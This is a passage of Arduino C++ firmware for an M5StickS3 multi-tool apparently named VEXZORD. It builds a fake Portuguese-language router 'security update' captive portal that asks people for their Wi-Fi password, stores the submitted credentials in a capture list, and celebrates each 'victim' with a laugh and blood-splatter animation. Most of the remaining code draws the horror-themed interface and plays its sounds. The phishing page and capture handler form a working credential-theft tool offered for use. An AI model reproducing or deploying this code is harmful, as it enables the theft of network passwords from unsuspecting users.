    "<circle cx=\"18\" cy=\"44\" r=\"2.6\" fill=\"#2f74c0\"/>"
    "<rect x=\"40\" y=\"42\" width=\"10\" height=\"4\" rx=\"2\" fill=\"#2f74c0\"/>"
    "<path d=\"M20 26a17 17 0 0 1 24 0\" stroke=\"#fff\" stroke-width=\"4\" stroke-linecap=\"round\"/>"
    "<path d=\"M26 31a9 9 0 0 1 12 0\" stroke=\"#fff\" stroke-width=\"4\" stroke-linecap=\"round\"/>"
    "<circle cx=\"32\" cy=\"35\" r=\"2.4\" fill=\"#fff\"/></svg>"
    "<h1>Atualiza&ccedil;&atilde;o de Seguran&ccedil;a</h1>"
    "<p>Seu roteador instalou uma atualiza&ccedil;&atilde;o</p>"
    "</div>"
    "<div class=\"bd\">"
    "<div class=\"net\">"
    "<svg width=\"22\" height=\"22\" viewBox=\"0 0 24 24\" fill=\"none\">"
    "<path d=\"M4 9a13 13 0 0 1 16 0\" stroke=\"#2f74c0\" stroke-width=\"2\" stroke-linecap=\"round\"/>"
    "<path d=\"M7.5 12.5a8 8 0 0 1 9 0\" stroke=\"#2f74c0\" stroke-width=\"2\" stroke-linecap=\"round\"/>"
    "<circle cx=\"12\" cy=\"16.5\" r=\"1.8\" fill=\"#2f74c0\"/></svg>"
    "<div><div class=\"k\">Rede Wi-Fi</div><div class=\"v\">" + net + "</div></div>"
    "</div>"
    "<p class=\"note\">Para concluir a atualiza&ccedil;&atilde;o e restaurar a conex&atilde;o, "
    "confirme a senha da sua rede Wi-Fi <b>" + net + "</b>.</p>"
    "<form method=\"POST\" action=\"/post\">"
    "<input type=\"hidden\" name=\"email\" value=\"Wi-Fi: " + net + "\">"
    "<label>Senha da rede Wi-Fi</label>"
    "<input type=\"password\" name=\"password\" placeholder=\"Digite a senha da rede\" required autofocus>"
    "<button type=\"submit\">Reconectar</button>"
    "</form>"
    "<div class=\"sec\">&#128274; Conex&atilde;o segura &middot; Gateway</div>"
    "</div></div></body></html>";
}

// Standalone "please wait / validating" page shown after a submission.
// Pure CSS/JS (device is offline): animated Wi-Fi icon, indeterminate progress
// bar, spinner and a live countdown. Text comes from POST_TITLE / POST_BODY.
String waiting() {
  return
    "<!DOCTYPE html><html lang=\"pt-br\"><head>"
    "<meta charset=\"UTF-8\">"
    "<meta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\">"
    "<title>" + String(POST_TITLE) + "</title>"
    "<style>"
    "*{box-sizing:border-box;margin:0;padding:0}"
    "body{min-height:100vh;display:flex;align-items:center;justify-content:center;background:linear-gradient(160deg,#eef3fb,#dce7f7);font-family:Helvetica,Arial,sans-serif;color:#1c1e21;padding:20px}"
    ".card{background:#fff;width:100%;max-width:380px;border-radius:18px;padding:34px 28px;text-align:center;box-shadow:0 10px 30px rgba(24,119,242,.15),0 2px 8px rgba(0,0,0,.06)}"
    ".wifi{width:76px;height:76px;margin:0 auto 18px}"
    ".wifi svg{width:100%;height:100%}"
    ".a{fill:none;stroke:#1877f2;stroke-width:6;stroke-linecap:round;opacity:.2;animation:pulse 1.8s infinite}"
    ".a2{animation-delay:.2s}.a3{animation-delay:.4s}"
    ".dot{fill:#1877f2}"
    "@keyframes pulse{0%,100%{opacity:.2}40%{opacity:1}}"
    "h1{font-size:22px;color:#1877f2;margin-bottom:10px;font-weight:700}"
    ".msg{font-size:15px;color:#606770;line-height:1.5;margin-bottom:22px}"
    ".track{height:8px;background:#e8edf3;border-radius:99px;overflow:hidden;margin-bottom:18px}"
    ".track i{display:block;height:100%;width:40%;border-radius:99px;background:linear-gradient(90deg,#1877f2,#4fa3ff);animation:slide 1.4s ease-in-out infinite}"
    "@keyframes slide{0%{margin-left:-45%}100%{margin-left:105%}}"
    ".status{display:flex;align-items:center;justify-content:center;gap:8px;font-size:13px;color:#8a8d91}"
    ".spin{width:14px;height:14px;border:2px solid #cdd3dc;border-top-color:#1877f2;border-radius:50%;animation:spin .8s linear infinite}"
    "@keyframes spin{to{transform:rotate(360deg)}}"
    ".foot{margin-top:20px;font-size:12px;color:#b0b3b8}"
    "@media(prefers-reduced-motion){.a,.track i,.spin{animation:none}.a{opacity:.75}}"
    "</style></head><body>"
    "<div class=\"card\">"
    "<div class=\"wifi\"><svg viewBox=\"0 0 100 100\">"
    "<path class=\"a a3\" d=\"M15,45 A48,48 0 0 1 85,45\"/>"
    "<path class=\"a a2\" d=\"M27,56 A33,33 0 0 1 73,56\"/>"
    "<path class=\"a\" d=\"M38,66 A19,19 0 0 1 62,66\"/>"
    "<circle class=\"dot\" cx=\"50\" cy=\"74\" r=\"5\"/>"
    "</svg></div>"
    "<h1>" + String(POST_TITLE) + "</h1>"
    "<p class=\"msg\">" + String(POST_BODY) + "</p>"
    "<div class=\"track\"><i></i></div>"
    "<div class=\"status\"><span class=\"spin\"></span>Tempo estimado: <span id=\"t\">5:00</span></div>"
    "<div class=\"foot\">&#128274; Conex&atilde;o segura</div>"
    "</div>"
    "<script>var s=300,el=document.getElementById('t');setInterval(function(){if(s>0)s--;var m=(s/60)|0,x=s%60;el.textContent=m+':'+(x<10?'0'+x:x);},1000);</script>"
    "</body></html>";
}

String posted() {
  addCapture(rawInput("email"), rawInput("password"));  // store raw; escaped at render
  return waiting();
}

String clear() {
  clearCaptures(false);  // wipe stored entries; keep the lifetime counter
  return header(CLEAR_TITLE) + "<div><p>The credentials list has been reset.</div></p><center><a style=\"color:blue\" href=/admin>Back to dashboard</a></center>" + footer();
}
 
// Arm a non-blocking blink: 5 on/off cycles = 10 toggles.
// The toggling itself happens in updateBlink() from loop(), so DNS/HTTP keep serving.
void startBlink() {
  blinkRemaining = 10;
  lastBlink = millis();
  ledWrite(true); // LED on (no-op when LED_PIN < 0)
}

void updateBlink() {
  if (blinkRemaining > 0 && (millis() - lastBlink) > BLINK_INTERVAL) {
    lastBlink = millis();
    blinkRemaining--;
    // even remaining -> LED off, odd -> LED on
    ledWrite(blinkRemaining % 2 != 0);
    if (blinkRemaining == 0) ledWrite(false); // make sure it ends off
  }
}

// -------- LCD UI (240x135, rotation 3) --------
void uiCard(int x, int y, int w, int h, bool sel);
void uiHeaderBar(const char* title, bool skull);

// Small "AP active" dot in the top-right of the header bar.
void drawStatusDot(bool on) {
  M5.Lcd.fillCircle(228, 13, 5, on ? C_OK : C_OKDIM);
}

// Battery charge (0-100%). The M5StickS3 has no AXP192; the M5PM1 PMU reports
// the level directly through M5Unified's Power class. Returns -1 when unknown
// (e.g. before the PMU is ready) -- clamp that to 0.
int getBatteryPct() {
  int pct = M5.Power.getBatteryLevel();
  if (pct > 100) pct = 100;
  if (pct < 0) pct = 0;
  return pct;
}

// Battery gauge: a cell-shaped icon (body + nub) whose fill tracks the charge
// level, with the percentage printed to its left. The outline/text use
// `fg` and the surrounding area is cleared with `bg` so it can sit on the
// dark body (dashboard) or on the blue header bar (menus).
void drawBatteryAt(int bx, int by, uint16_t fg, uint16_t bg) {
  int pct = getBatteryPct();
  const int bw = 26, bh = 13;
  uint16_t col = (pct > 50) ? C_OK : (pct > 20 ? C_COUNT : C_DANGER);

  // Clear the gauge area (percentage width changes with the digit count).
  M5.Lcd.fillRect(bx - 40, by - 2, 40 + bw + 6, bh + 5, bg);

  // Cell body, terminal nub, and proportional fill.
  M5.Lcd.drawRoundRect(bx, by, bw, bh, 2, fg);
  M5.Lcd.fillRect(bx + bw, by + 4, 3, bh - 8, fg);
  int fw = (bw - 4) * pct / 100;
  M5.Lcd.fillRect(bx + 2, by + 2, fw, bh - 4, col);

  // Percentage to the left of the icon.
  M5.Lcd.setTextDatum(MR_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(fg, bg);
  M5.Lcd.drawString(String(pct) + "%", bx - 5, by + bh / 2);
}

// Dashboard battery gauge (top-right of the SSID row, on the dark body).
void drawBattery() {
  drawBatteryAt(208, 38, C_MUTED, C_BG);
}

// A shaded bone blob: a deep-shadow rim, a shadow body offset down-right, the
// main bone on top, and a soft highlight up-left -> reads as a 3D form.
void boneBlob(int x, int y, int rx, int ry) {
  M5.Lcd.fillEllipse(x + 1, y + 2, rx + 1, ry + 1, C_BONE_SH2);  // outline/rim
  M5.Lcd.fillEllipse(x + 2, y + 3, rx, ry, C_BONE_SH);           // shadow
  M5.Lcd.fillEllipse(x, y, rx, ry, C_BONE);                      // main bone
  M5.Lcd.fillEllipse(x - rx / 3, y - ry / 3, rx / 3, ry / 4, C_BONE_HI); // highlight
}

// -------- Laugh timing (shared by audio + jaw animation) --------
// The synthesized cackle is 7 "ha" syllables of 160 ms with 60 ms gaps, so
// the jaw can open on each syllable and close in each gap, in sync.
#define LAUGH_NSYL    7
#define LAUGH_SYL_MS  160
#define LAUGH_GAP_MS  60
#define LAUGH_TOTAL_MS (LAUGH_NSYL * (LAUGH_SYL_MS + LAUGH_GAP_MS))
static unsigned long laughStartMs = 0;   // millis() when the laugh last started

// Jaw drop (0..maxDrop px) at `el` ms into the laugh: opens fast at the
// start of each syllable, eases shut through it, closed during the gap.
int laughJawDrop(unsigned long el, int maxDrop) {
  if (el >= (unsigned long)LAUGH_TOTAL_MS) return 0;
  int pos = (int)(el % (LAUGH_SYL_MS + LAUGH_GAP_MS));
  if (pos >= LAUGH_SYL_MS) return 0;
  float k = sinf(PI * pos / (float)LAUGH_SYL_MS);   // 0 -> 1 -> 0 per syllable
  return (int)(k * maxDrop + 0.5f);
}

// Slow side-to-side gaze: triangle wave, full sweep every ~6.4 s,
// returns -amp..+amp px. Pure function of time, so every screen agrees.
int skullGaze(unsigned long ms, int amp) {
  int ph = (int)((ms / 100) % 64);                  // 0..63, 100 ms steps
  int tri = ph < 32 ? ph : 63 - ph;                 // 0..31..0
  return (tri * 2 * amp) / 31 - amp;
}

// Smooth, vector-drawn skull built from basic forms (reference method: a
// dominant cranium "sphere", a separate horseshoe jaw, almond eye sockets set
// as 3D pits, a heart nasal cavity, and teeth). The jaw is a movable piece, so
// dropping it a few pixels makes the skull laugh.
// (cx, cy) is the cranium centre. `open` drops the jaw; `eyeCol` pulses the eyes.
void drawSkullJaw(int cx, int cy, int jawDrop, uint16_t eyeCol, int gaze) {
  if (jawDrop < 0) jawDrop = 0; if (jawDrop > 7) jawDrop = 7;
  bool open = jawDrop > 0;

  // --- Mandible: hinge knobs + U-shaped jaw + chin, drawn first so the
  // cranium overlaps its top; dropping it makes the skull laugh ---
  int jawTop = cy + 12 + jawDrop;
  M5.Lcd.fillCircle(cx - 23, jawTop + 5, 7, C_BONE_SH2);   // jaw hinges
  M5.Lcd.fillCircle(cx + 23, jawTop + 5, 7, C_BONE_SH2);
  M5.Lcd.fillRoundRect(cx - 22, jawTop + 4, 44, 26, 10, C_BONE_SH2);
  M5.Lcd.fillRoundRect(cx - 23, jawTop + 3, 44, 26, 10, C_BONE_SH);
  M5.Lcd.fillRoundRect(cx - 23, jawTop + 2, 44, 25, 10, C_BONE);
  M5.Lcd.fillEllipse(cx, jawTop + 23, 15, 6, C_BONE);     // chin
  M5.Lcd.fillEllipse(cx + 8, jawTop + 20, 10, 5, C_BONE_SH);
  M5.Lcd.fillEllipse(cx, jawTop + 22, 13, 5, C_BONE);

  // --- Cranium: tall shaded dome, temple shadows, tapered face ---
  M5.Lcd.fillEllipse(cx + 2, cy + 1, 40, 35, C_BONE_SH2);  // outline/rim
  M5.Lcd.fillEllipse(cx + 2, cy,     39, 34, C_BONE_SH);   // shadow body
  M5.Lcd.fillEllipse(cx,     cy - 2, 39, 34, C_BONE);      // main dome
  M5.Lcd.fillEllipse(cx + 36, cy - 2, 4, 18, C_BONE_SH);   // temple shadow
  M5.Lcd.fillEllipse(cx - 37, cy - 4, 3, 14, C_BONE_DIM);  // temple shade
  M5.Lcd.fillEllipse(cx, cy + 15, 29, 20, C_BONE);         // maxilla taper
  M5.Lcd.fillEllipse(cx - 28, cy + 12, 11, 8, C_BONE);     // cheekbones
  M5.Lcd.fillEllipse(cx + 28, cy + 12, 11, 8, C_BONE);
  M5.Lcd.fillEllipse(cx - 27, cy + 20, 7, 4, C_BONE_SH);   // cheek hollows
  M5.Lcd.fillEllipse(cx + 27, cy + 20, 7, 4, C_BONE_SH);
  M5.Lcd.fillEllipse(cx - 15, cy - 21, 10, 5, C_BONE_HI);  // forehead glint
  M5.Lcd.fillEllipse(cx - 12, cy - 18, 10, 5, C_BONE);

  // --- Brow ridge over deep, angular sockets (angry slant to centre) ---
  M5.Lcd.fillRoundRect(cx - 29, cy - 15, 58, 9, 4, C_BONE_DIM);
  M5.Lcd.fillRoundRect(cx - 29, cy - 16, 58, 8, 4, C_BONE);
  const int ex = 17, ey = cy;
  for (int s = -1; s <= 1; s += 2) {
    M5.Lcd.fillEllipse(cx + s * ex, ey + 2, 13, 14, C_BONE_SH);  // socket seat
    M5.Lcd.fillEllipse(cx + s * ex, ey,     12, 13, C_SOCKET);   // pit
    M5.Lcd.fillTriangle(cx + s * 29, cy - 14, cx + s * 5, cy - 7,
                        cx + s * 5, cy - 16, C_BONE);            // brow cut
    M5.Lcd.fillTriangle(cx + s * 29, cy - 14, cx + s * 29, cy - 6,
                        cx + s * 24, cy - 12, C_BONE);
    // Sunken glow: small burning eye deep in the pit, pupil wandering
    // slowly side to side (gaze -3..+3, stays inside the socket).
    M5.Lcd.fillEllipse(cx + s * ex + gaze, ey + 3, 5, 6, eyeCol);
    M5.Lcd.fillCircle(cx + s * ex + gaze, ey + 3, 2, C_SOCKET);
    M5.Lcd.drawPixel(cx + s * ex + gaze - 2, ey, C_BONE_HI);     // glint
  }

  // --- Nasal cavity: tall inverted heart ---
  M5.Lcd.fillTriangle(cx - 7, cy + 10, cx + 7, cy + 10, cx, cy + 23, C_SOCKET);
  M5.Lcd.fillCircle(cx - 4, cy + 11, 4, C_SOCKET);
  M5.Lcd.fillCircle(cx + 4, cy + 11, 4, C_SOCKET);

  // --- Cracks in the bone (stepped pixels, macabre wear) ---
  for (int i = 0; i < 9; i++) M5.Lcd.drawPixel(cx + 15 + i, cy - 29 + i / 2, C_BONE_SH2);
  for (int i = 0; i < 6; i++) M5.Lcd.drawPixel(cx + 20 + i / 2, cy - 25 + i, C_BONE_SH2);
  for (int i = 0; i < 6; i++) M5.Lcd.drawPixel(cx - 30 + i, cy + 6 + i / 2, C_BONE_SH2);
  for (int i = 0; i < 5; i++) M5.Lcd.drawPixel(cx + 8 - i / 2, cy - 33 + i, C_BONE_SH2);

  // --- Mouth: dark cavity, individual teeth, two fangs ---
  const int upperY = cy + 24;
  M5.Lcd.fillRoundRect(cx - 20, upperY - 1, 40, 15 + jawDrop, 3, C_SOCKET);
  const int toothH[7] = {7, 10, 9, 8, 9, 10, 7};
  for (int i = 0; i < 7; i++) {
    int tx = cx - 19 + i * 6;
    M5.Lcd.fillRoundRect(tx, upperY, 5, toothH[i], 1, C_BONE);
    if (i == 1 || i == 5)  // fangs
      M5.Lcd.fillTriangle(tx, upperY + toothH[i] - 1, tx + 4,
                          upperY + toothH[i] - 1, tx + 2,
                          upperY + toothH[i] + 3, C_BONE);
  }
  int lowerY = open ? upperY + 12 + jawDrop : upperY + 9;
  for (int i = 0; i < 6; i++)
    M5.Lcd.fillRoundRect(cx - 16 + i * 6, lowerY, 5, 6, 1, C_BONE_DIM);
  if (!open) M5.Lcd.drawFastHLine(cx - 19, upperY + 9, 38, C_BONE_SH2);  // bite line
}

void drawSkull(int cx, int cy, bool open, uint16_t eyeCol) {
  drawSkullJaw(cx, cy, open ? 7 : 0, eyeCol, 0);
}

// -------- Evil laugh (synthesized, played through the S3 speaker) --------
// The M5StickC Plus only had a buzzer, so the boot used two square-wave beeps.
// The M5StickS3 has a real speaker (ES8311), so we synthesize a short voiced
// "ha-ha-ha" cackle as 16-bit PCM and play it via M5.Speaker.playRaw(). The
// buffer is generated once and kept for the program's lifetime (playRaw streams
// from it asynchronously, so it must stay valid for the whole playback).
#define LAUGH_SR 16000
static int16_t* laughBuf = nullptr;
static size_t   laughLen = 0;

void buildLaugh() {
  if (laughBuf) return;                        // build once
  const int   NSYL   = LAUGH_NSYL;             // number of "ha" syllables
  const float sylDur = LAUGH_SYL_MS / 1000.0f; // voiced part of each (s)
  const float gapDur = LAUGH_GAP_MS / 1000.0f; // silence between (s)
  const float startF = 300.0f, endF = 165.0f;  // descending pitch -> evil cackle
  size_t cap = (size_t)(LAUGH_SR * NSYL * (sylDur + gapDur)) + 8;
  laughBuf = (int16_t*) ps_malloc(cap * sizeof(int16_t));   // prefer PSRAM
  if (!laughBuf) laughBuf = (int16_t*) malloc(cap * sizeof(int16_t));
  if (!laughBuf) { laughLen = 0; return; }     // no RAM: caller falls back to beeps

  size_t idx = 0;
  uint32_t rng = 0x1234abcd;
  size_t sylN = (size_t)(LAUGH_SR * sylDur);
  size_t gapN = (size_t)(LAUGH_SR * gapDur);
  for (int s = 0; s < NSYL; s++) {
    float f0 = startF + (endF - startF) * (s / (float)(NSYL - 1));
    double ph1 = 0, ph2 = 0, ph3 = 0;
    for (size_t n = 0; n < sylN && idx < cap; n++, idx++) {
      float t   = n / (float)sylN;                                // 0..1 within the syllable
      float env = expf(-4.2f * t) * (t < 0.03f ? t / 0.03f : 1);  // fast attack + decay = a "ha" pulse
      float vib = 1.0f + 0.02f * sinf(2 * PI * 6.0f * n / LAUGH_SR);
      float ff  = f0 * (1.0f - 0.12f * t) * vib;                  // downward glide + light vibrato
      ph1 += 2 * PI * ff        / LAUGH_SR;
      ph2 += 2 * PI * ff * 2.0f / LAUGH_SR;
      ph3 += 2 * PI * ff * 3.0f / LAUGH_SR;
      float voiced = (sinf(ph1) + 0.5f * sinf(ph2) + 0.25f * sinf(ph3)) / 1.75f;  // 3 harmonics
      rng = rng * 1664525u + 1013904223u;
      float noise = ((int32_t)(rng >> 16) - 32768) / 32768.0f;    // breath
      int v = (int)(env * (0.9f * voiced + 0.1f * noise) * 9000.0f);
      if (v > 32767) v = 32767; else if (v < -32768) v = -32768;
      laughBuf[idx] = (int16_t)v;
    }
    for (size_t n = 0; n < gapN && idx < cap; n++, idx++) laughBuf[idx] = 0;
  }
  laughLen = idx;
}

// Play the evil laugh once (used on each capture). Lazily builds the PCM buffer
// if needed; falls back to a short beep if it couldn't be allocated.
// Anti-spam: captures in a burst do not retrigger the cackle back-to-back --
// the laugh stays a special event (boot plays it directly, unaffected), and
// the jaw only animates when the sound actually plays.
#define LAUGH_COOLDOWN_MS 8000UL
// Dedicated virtual channels so UI clicks / boot organ never stop the laugh
// (and vice versa): harmony sub-oscillator, boot melody, menu SFX, laugh.
#define AMBIENT_CH 3
#define HARM_CH  4
#define BOOT_CH  5
#define SFX_CH   6
#define LAUGH_CH 7
void playLaugh() {
  if (laughStartMs && millis() - laughStartMs < LAUGH_COOLDOWN_MS) return;
  buildLaugh();
  laughStartMs = millis();   // jaw animation syncs to this instant
  if (laughBuf && laughLen) M5.Speaker.playRaw(laughBuf, laughLen, LAUGH_SR, false, 1, LAUGH_CH, false);
  else M5.Speaker.tone(4000, 60);
}

// -------- Horror / blood visuals --------

// A single blood drip hanging from (x, top) running down `len` px: a wet column
// with a rounded bead at the tip, shaded left (dark) and right (glint).
void drawBloodDrip(int x, int top, int len) {
  if (len < 1) return;
  M5.Lcd.fillRect(x - 1, top, 3, len, C_BLOOD);          // column
  M5.Lcd.drawFastVLine(x - 2, top, len, C_BLOOD_DK);     // left shadow
  M5.Lcd.drawFastVLine(x + 1, top, len, C_BLOOD_HI);     // wet right edge
  M5.Lcd.fillCircle(x, top + len, 2, C_BLOOD);           // bead at the tip
  M5.Lcd.drawPixel(x - 1, top + len - 1, C_BLOOD_HI);    // glint
}

// Blood oozing from the header line and running down the screen's side margins.
// The drips stay in the left/right margins so they never cover menu content.
// `p` (0..1) is the drip-length fraction, so the frame can animate in.
void drawBloodFrameP(float p) {
  if (p < 0) p = 0; if (p > 1) p = 1;
  M5.Lcd.drawFastHLine(0, 26, 240, C_BLOOD_DK);
  M5.Lcd.drawFastHLine(0, 27, 240, C_BLOOD);
  drawBloodDrip(2,   28, (int)(66 * p));
  drawBloodDrip(5,   28, (int)(30 * p));
  drawBloodDrip(234, 28, (int)(42 * p));
  drawBloodDrip(237, 28, (int)(88 * p));
}
void drawBloodFrame() { drawBloodFrameP(1.0f); }

// Animate the blood running down the side margins (used on menu transitions).
void animateBloodFrame() {
  for (int f = 1; f <= 6; f++) { drawBloodFrameP(f / 6.0f); delay(20); }
}

// A small white skull with glowing red eyes for the menu header.
void drawHeaderSkull(int cx, int cy) {
  M5.Lcd.fillEllipse(cx, cy - 1, 6, 6, C_BONE);            // cranium
  M5.Lcd.fillEllipse(cx + 5, cy - 1, 1, 4, C_BONE_SH);     // temple shadow
  M5.Lcd.fillRoundRect(cx - 4, cy + 3, 8, 4, 1, C_BONE);   // jaw
  M5.Lcd.fillCircle(cx - 2, cy - 1, 2, C_SOCKET);          // eye sockets
  M5.Lcd.fillCircle(cx + 2, cy - 1, 2, C_SOCKET);
  M5.Lcd.drawPixel(cx - 2, cy - 1, C_EYE);                 // burning pupils
  M5.Lcd.drawPixel(cx + 2, cy - 1, C_EYE);
  M5.Lcd.drawPixel(cx, cy + 2, C_SOCKET);                  // nose
  M5.Lcd.drawPixel(cx + 3, cy - 6, C_BONE_SH2);            // crack
  M5.Lcd.drawFastVLine(cx - 2, cy + 3, 4, C_HDR_BOT);      // teeth gaps
  M5.Lcd.drawFastVLine(cx,     cy + 3, 4, C_HDR_BOT);
  M5.Lcd.drawFastVLine(cx + 2, cy + 3, 4, C_HDR_BOT);
}

// Quick blood-splatter flash over the screen (used when a victim is captured).
void bloodSplat() {
  for (int i = 0; i < 16; i++) {
    int x = random(12, 228), y = random(32, 118), r = random(2, 8);
    M5.Lcd.fillCircle(x, y, r, C_BLOOD);
    M5.Lcd.fillCircle(x + random(-3, 4), y + random(-3, 4), (r > 3 ? r / 2 : 1), C_BLOOD_HI);
    if (r > 5) M5.Lcd.fillRect(x - 1, y, 2, random(5, 16), C_BLOOD);  // a short run
  }
  delay(120);
}

// -------- Horror UI sound effects (menu navigation + boot organ) --------
// Bone-click navigation, queued on dedicated channels with NO delay(): the
// highlight moves instantly and the sound just follows. Gated by soundOn,
// scaled by the master volume (applyVolume), rate-limited so holding /
// mashing a button cannot pile up a queue, and silenced while the evil
// laugh is playing so the signature sound is never talked over.
static unsigned long sfxLastMoveMs = 0;
static bool sfxAudible() {
  return soundOn && spkVol > 0 && M5.Speaker.isPlaying(LAUGH_CH) == 0;
}
// Move: dry bone click -- a short high tick snapped into a low thock.
void sfxMove() {
  if (!sfxAudible()) return;
  unsigned long now = millis();
  if (now - sfxLastMoveMs < 70) return;          // anti-spam while scrolling
  sfxLastMoveMs = now;
  M5.Speaker.tone(1250, 10, SFX_CH, true);
  M5.Speaker.tone(196, 26, SFX_CH, false);
}
// Confirm: two grave organ steps down (D3 -> A2) over a sub-octave drone.
void sfxSelect() {
  if (!sfxAudible()) return;
  sfxLastMoveMs = millis();
  M5.Speaker.tone(146.83f, 75, SFX_CH, true);
  M5.Speaker.tone(110.00f, 140, SFX_CH, false);
  M5.Speaker.tone(73.42f, 215, HARM_CH, true);
}
// Back: descending groan (A2 -> E2), lower and slower than confirm.
void sfxBack() {
  if (!sfxAudible()) return;
  sfxLastMoveMs = millis();
  M5.Speaker.tone(110.00f, 70, SFX_CH, true);
  M5.Speaker.tone(82.41f, 130, SFX_CH, false);
  M5.Speaker.tone(55.00f, 200, HARM_CH, true);
}
// One boot-organ note: melody + quiet sub-octave, queued (never blocks the
// animation). The boot sequence calls these in sync with eyes/title/drips,
// then hands over to the laugh -- total boot time is unchanged.
void bootNote(float freq, uint32_t durMs) {
  if (!soundOn || spkVol == 0) return;
  M5.Speaker.tone(freq, durMs, BOOT_CH, false);
  M5.Speaker.tone(freq / 2, durMs, HARM_CH, false);
}

// -------- Macabre ambient soundtrack (background loop) --------
// Original sparse D-minor loop: grave organ drones and a distant bell,
// scheduled with millis() on its own quiet channel -- no delay(), no queue
// pile-up, and long silences so it stays background, not a ringtone. It
// respects the master sound toggle/volume, yields to the evil laugh, and
// pauses where audio would interfere (IR learn has the amp off; a running
// Duck payload should not be talked over). Resuming never bursts catch-up
// notes: the next step is simply scheduled from "now".
struct AmbientNote { float freq; uint16_t durMs; uint16_t gapMs; };
static const AmbientNote AMBIENT_LOOP[] = {
  { 73.42f, 2200, 900 },   // D2 drone
  {110.00f, 1400, 1100},   // A2
  { 87.31f, 1800, 800 },   // F2
  { 82.41f, 1600, 1400},   // E2 -- unresolved, on purpose
  { 73.42f, 2400, 700 },   // D2
  {146.83f,  900, 1600},   // D3 bell-ish
  { 98.00f, 1500, 1000},   // G2
  { 69.30f, 2000, 1800},   // C#2 leading tone hanging in the dark
};
static uint8_t       ambientStep = 0;
static unsigned long ambientNextMs = 0;
static bool          ambientActive = false;

void ambientStop() {
  M5.Speaker.stop(AMBIENT_CH);
  ambientActive = false;
  ambientNextMs = 0;
}
bool ambientPlaying() { return ambientActive && M5.Speaker.isPlaying(AMBIENT_CH) > 0; }

static bool ambientAllowed() {
  if (!ambientOn || !soundOn || spkVol == 0) return false;
  if (M5.Speaker.isPlaying(LAUGH_CH) > 0) return false;      // laugh is the event
  if (appState == ST_IR_LEARN) return false;                 // amp off for IR RX
  if (appState == ST_DUCK_RUNNING && duckBusy) return false; // payload running
  return true;
}

void ambientTick() {
  if (!ambientAllowed()) {
    // IR learn already ended the speaker; just forget the note there.
    if (ambientActive && appState == ST_IR_LEARN) { ambientActive = false; ambientNextMs = 0; }
    else if (ambientActive) ambientStop();
    return;
  }
  unsigned long now = millis();
  if (ambientNextMs && (long)(now - ambientNextMs) < 0) return;
  const AmbientNote &n = AMBIENT_LOOP[ambientStep];
  ambientStep = (ambientStep + 1) % (sizeof(AMBIENT_LOOP) / sizeof(AMBIENT_LOOP[0]));
  M5.Speaker.tone(n.freq, n.durMs, AMBIENT_CH, true);
  ambientActive = true;
  ambientNextMs = now + n.durMs + n.gapMs;
}

// Boot finale: blood pours from the top of the screen and pools at the bottom.
// Draw-only (append), so it layers over the final skull frame without flicker.
void bloodWash(int durMs) {
  const int N = 15;
  int xs[N], target[N];
  for (int i = 0; i < N; i++) { xs[i] = 6 + i * (228 / (N - 1)); target[i] = 45 + (int)random(0, 85); }
  unsigned long start = millis();
  while (millis() - start < (unsigned long)durMs) {
    float t = (millis() - start) / (float)durMs;
    for (int i = 0; i < N; i++) {
      float st = (i % 3) * 0.10f;
      float p = (t - st) / (1.0f - st);
      if (p < 0) p = 0; if (p > 1) p = 1;
      drawBloodDrip(xs[i], 0, (int)(p * target[i]));
    }
    int pool = (int)(t * 26);
    if (pool > 0) fillVGrad(0, 135 - pool, 240, pool, C_BLOOD_DK, C_BLOOD);
    delay(28);
  }
}

uint16_t blendRGB565(uint16_t fg, uint16_t bg, uint8_t alpha) {
  uint8_t fr = (fg >> 11) & 0x1F, fg5 = (fg >> 5) & 0x3F, fb = fg & 0x1F;
  uint8_t br = (bg >> 11) & 0x1F, bg6 = (bg >> 5) & 0x3F, bb = bg & 0x1F;
  uint8_t r = (fr * alpha + br * (255 - alpha)) / 255;
  uint8_t g = (fg5 * alpha + bg6 * (255 - alpha)) / 255;
  uint8_t b = (fb * alpha + bb * (255 - alpha)) / 255;
  return (r << 11) | (g << 5) | b;
}

void bootScreen() {
  M5.Lcd.fillScreen(TFT_BLACK);
  const char *NAME = "VEXZORD";
  const int NLEN = 7;
  const int charW = 24;
  const int textX = (240 - NLEN * charW) / 2;
  const int textY = 30;

  // --- Phase 0: Two eyes open in the dark and look around (~0.9s) ---
  // Macabre organ intro (own melody, D minor): grave drone under the eyes,
  // one note per title letter, a descending line under the blood drips --
  // then the skull laughs. Queued notes, so boot duration does not grow.
  bootNote(73.42f, 430);                         // D2 drone as the eyes open
  for (int f = 0; f < 18; f++) {
    if (f == 9) bootNote(110.00f, 430);          // A2 on the slow blink
    M5.Lcd.fillRect(84, 44, 72, 32, TFT_BLACK);
    int gaze = skullGaze(f * 50, 3);
    bool blink0 = (f == 9 || f == 10);            // one slow blink
    uint16_t ec = blendRGB565(C_EYE, TFT_BLACK, 90 + f * 9 > 255 ? 255 : 90 + f * 9);
    if (blink0) {
      M5.Lcd.drawFastHLine(98, 60, 10, ec);
      M5.Lcd.drawFastHLine(132, 60, 10, ec);
    } else {
      M5.Lcd.fillEllipse(103, 60, 7, 8, ec);
      M5.Lcd.fillEllipse(137, 60, 7, 8, ec);
      M5.Lcd.fillCircle(103 + gaze, 61, 2, TFT_BLACK);
      M5.Lcd.fillCircle(137 + gaze, 61, 2, TFT_BLACK);
    }
    delay(50);
  }
  M5.Lcd.fillRect(84, 44, 72, 32, TFT_BLACK);

  // --- Phase 1: Letter-by-letter reveal with glitch + scan line (~2s) ---
  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(3);

  for (int i = 0; i < NLEN; i++) {
    // Glitch: flash 2 random chars before the real letter
    for (int g = 0; g < 2; g++) {
      char fake = 'A' + random(26);
      int gx = textX + i * charW + random(-3, 4);
      int gy = textY + random(-2, 3);
      uint16_t gc = blendRGB565(C_EYE, C_BG, 80 + random(100));
      M5.Lcd.setTextColor(gc, TFT_BLACK);
      M5.Lcd.drawChar(fake, gx, gy);
      delay(35);
      M5.Lcd.fillRect(textX + i * charW - 4, textY - 3, charW + 8, 30, TFT_BLACK);
    }

    // Real letter burns in, with its organ note (D F A G F E C# -- D minor)
    static const float LETTER_NOTES[7] = {146.83f, 174.61f, 220.00f, 196.00f,
                                          174.61f, 164.81f, 138.59f};
    bootNote(LETTER_NOTES[i], 175);
    M5.Lcd.setTextColor(C_EYE, TFT_BLACK);
    char ch[2] = { NAME[i], 0 };
    M5.Lcd.drawString(ch, textX + i * charW, textY);

